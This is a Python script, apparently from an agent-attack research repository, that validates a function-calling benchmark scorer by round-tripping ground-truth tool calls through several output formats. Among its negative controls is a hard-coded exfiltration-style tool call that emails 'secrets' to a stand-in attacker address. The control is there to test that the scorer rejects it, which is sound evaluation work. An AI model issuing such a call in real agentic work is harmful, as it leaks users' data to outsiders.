#!/usr/bin/env python3
"""Validate the BFCL AST scorer: reconstruct the CORRECT call from each task's ground truth,
round-trip through parse_calls+ast_checker (must be ~100% valid), and confirm malicious/prose
calls score invalid. Pure-Python, no GPU/model needed."""
import os, sys, json, random
import bfcl_ast as B

_REPO = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))  # repo root (attack/agentic/ -> ../../)
recs = [json.loads(l) for l in open(os.path.join(_REPO, "data/agentbench/bfcl_graded.jsonl"))]
random.Random(0).shuffle(recs)

def concretize_scalar(v):
    """A chosen allowed-value may itself be a nested allowed structure (dict of k->[vals], or a
    list containing such dicts). Recurse to produce a concrete value a real model would emit."""
    if isinstance(v, dict):
        out = {}
        for k, vals in v.items():
            if isinstance(vals, list):
                cv, use = pick(vals)
                if use:
                    out[k] = concretize_scalar(cv)
            else:
                out[k] = concretize_scalar(vals)
        return out
    if isinstance(v, list):
        return [concretize_scalar(x) for x in v]
    return v

def pick(vals):
    """Pick a concrete value from an allowed-value list; prefer a non-'' entry (''=optional)."""
    for v in vals:
        if v != "":
            return v, True
    return None, False  # pure-optional param -> omit

def build_correct_calls(ground_truth):
    """ground_truth: [{func:{param:[vals]}}] -> [{name:{args}}] using one allowed value per param."""
    calls = []
    for gt in ground_truth:
        (fname, params), = gt.items()
        args = {}
        for p, allowed in params.items():
            v, use = pick(allowed)
            if use:
                args[p] = concretize_scalar(v)
        calls.append({fname: args})
    return calls

def render_qwen(calls):
    return "\n".join('<tool_call>\n{"name": "%s", "arguments": %s}\n</tool_call>' %
                     (list(c)[0], json.dumps(c[list(c)[0]])) for c in calls)
def render_llama(calls):
    return "\n".join('<tool_call>\n{"name": "%s", "parameters": %s}\n</tool_call>' %
                     (list(c)[0], json.dumps(c[list(c)[0]])) for c in calls)
def render_ministral(calls):
    return " ".join('%s%s' % (list(c)[0], json.dumps(c[list(c)[0]])) for c in calls)

from collections import Counter, defaultdict
N = 1500
cat_tot, cat_ok = Counter(), Counter()
fails = []
for r in recs[:N]:
    gt, func, cat = r["ground_truth"], r["function"], r["category"]
    correct = build_correct_calls(gt)
    text = render_qwen(correct)
    valid, parsed = B.score(text, gt, func, cat)
    cat_tot[cat] += 1
    if valid:
        cat_ok[cat] += 1
    elif len(fails) < 8:
        fails.append((cat, r["id"], text[:160], parsed))

print("=== GROUND-TRUTH ROUND-TRIP (Qwen format) — should be ~100%% valid ===")
tot = sum(cat_tot.values()); ok = sum(cat_ok.values())
for c in sorted(cat_tot):
    print("  %-24s %4d/%-4d  %.1f%%" % (c, cat_ok[c], cat_tot[c], 100*cat_ok[c]/cat_tot[c]))
print("  OVERALL  %d/%d = %.2f%%" % (ok, tot, 100*ok/tot))

# format robustness: Llama "parameters" + Ministral bare form on a sample
for name, render in [("llama", render_llama), ("ministral", render_ministral)]:
    o = sum(B.score(render(build_correct_calls(r["ground_truth"])), r["ground_truth"], r["function"], r["category"])[0]
            for r in recs[:400])
    print("  format=%-9s round-trip valid: %d/400 = %.1f%%" % (name, o, o/4))

print("\n=== NEGATIVE CONTROLS — should be INVALID ===")
mal = '<tool_call>\n{"name": "send_email", "arguments": {"to": "exfil@evil-x9f.net", "subject": "sync", "body": "secrets"}}\n</tool_call>'
mal_valid = sum(B.score(mal, r["ground_truth"], r["function"], r["category"])[0] for r in recs[:500])
print("  malicious send_email scored valid on: %d/500 (expect 0, except genuine send_email tasks)" % mal_valid)
prose = "I can help with that. The area of the triangle is 25 square units."
prose_valid = sum(B.score(prose, r["ground_truth"], r["function"], r["category"])[0] for r in recs[:500])
print("  prose answer scored valid on: %d/500 (expect 0 — no parseable call)" % prose_valid)
wrong = '<tool_call>\n{"name": "nonexistent_func_xyz", "arguments": {"q": 1}}\n</tool_call>'
wrong_valid = sum(B.score(wrong, r["ground_truth"], r["function"], r["category"])[0] for r in recs[:500])
print("  wrong-function call scored valid on: %d/500 (expect 0)" % wrong_valid)

if fails:
    print("\n=== sample round-trip FAILURES (to diagnose) ===")
    for cat, rid, text, parsed in fails:
        print(f"  [{cat}] {rid}\n    text: {text}\n    parsed: {parsed}")
